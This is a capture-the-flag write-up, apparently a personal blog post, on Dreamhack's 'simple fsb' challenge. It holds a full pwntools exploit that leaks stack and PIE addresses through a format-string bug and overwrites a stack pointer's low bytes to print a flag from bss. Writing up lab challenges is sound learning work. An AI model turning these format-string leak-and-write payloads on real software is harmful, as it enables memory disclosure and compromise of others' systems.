+++
date = '2026-05-24'
draft = false
title = 'Dreamhack simple fsb Writeup'
ShowToc = true
tags = ["Dreamhack", "pwn"]
+++


## Challenge overview
    
Simple fsb chall!
Can you read flag?

---

Inputting *1* will write the contents of flag at offset `0x4060`. Then, *2* is just a format string vuln. 

My idea for this was writing the bss address to the stack somewhere, and then dereferencing it via `%s`.

## Identifying the vulnerabilities

The thing though, we only have 80 bytes of input for our format string. That means that just writing the full address of pie + `0x4060` somewhere is impossible.

First things first, let's get write the flag in bss and then get a stack leak & a PIE leak.

```python
#cause flag read in 0x4060
p.recvuntil(b"> ")
p.sendline(b"1")

#receive leaks for PIE + stack
p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(b"2")
sleep(1)
p.sendline(b"%p.%19$p")
stack_leak, pie_leak = p.recvline().strip().split(b".")
stack_leak = int(stack_leak, 16)
pie_leak = int(pie_leak, 16)
```

Since we can't overwrite a full address, how about we find a preexisting pie leak, and just overwrite its two lower bytes? First, I tried exactly `%19$p`. At the time, I didn't realise it, but this was `rip` getting leaked and it would SIGSEGV.

So I found another one, at `%15$p`, at `0x48` from the stack leak. Now, for the actual format string vulnerability; we can do this with `fmtstr_payload` from pwntools, as long as we pass the value as *bytes* rather than hex, because that would overwrite the value with `0x0000000000004060` (`p64` representation of the hexa).

Sending it ourselves as `p16` and specifying the `write_size='short'` though did exactly what we needed it to do. Then, we can just printf `%15$s`, and we get the flag!

![challenge-screenshot](flag.png#center)

## The exploit

```python
from pwn import *
import time
elf =  ELF("./chall")

context.arch = 'amd64'
cyberedu = 'host8.dreamhack.games:16387'

ip, port = cyberedu.split(':')
port = int(port)


if args.REMOTE:
    p = remote(ip, port)
else:
    p = elf.process()
#4060 flag_buf
#printf vuln
#full relro

#leak stack, leak pie, write on the stack that val
#%s will dereference it. lol

start = 6

#0x7fffffffd910 e lit prima val din stack cu inputul nostru
#%n$p
#modify that
#%n$s will dereference and print za flag

#cause flag read in 0x4060
p.recvuntil(b"> ")
p.sendline(b"1")

#receive leaks for PIE + stack
p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(b"2")
sleep(1)
p.sendline(b"%p.%19$p")
stack_leak, pie_leak = p.recvline().strip().split(b".")
stack_leak = int(stack_leak, 16)
pie_leak = int(pie_leak, 16)

pie = pie_leak - 0x143e
flag = pie + 0x4060

stack_15 = stack_leak + 0x48

print(f"flagg at {hex(flag)} n stack_15 at {hex(stack_15)}")

writes = {
stack_15: p16(flag%0x10000)
}

payload = fmtstr_payload(6, writes, write_size='short')
print(len(payload))
#uh oops payload too long for full overwrite
#so then we need another approach - modify a value that already has a pie leak, and overwrite only the 2 lower bytes
#the one i used for the leak at %19$p was rip XD
#i changed it to 15
#ok
p.recvuntil(b"> ")
p.sendline(b"2")
sleep(1)
p.send(payload)

p.recvuntil(b"> ")
p.sendline(b"2")
sleep(1)
p.sendline(b"%15$s")

p.interactive()
```

---

As always, the full code can be found on my GitHub 
**[here](https://github.com/irinasusca/ctf-writeups/blob/main/dreamhack/fsb.py)**.
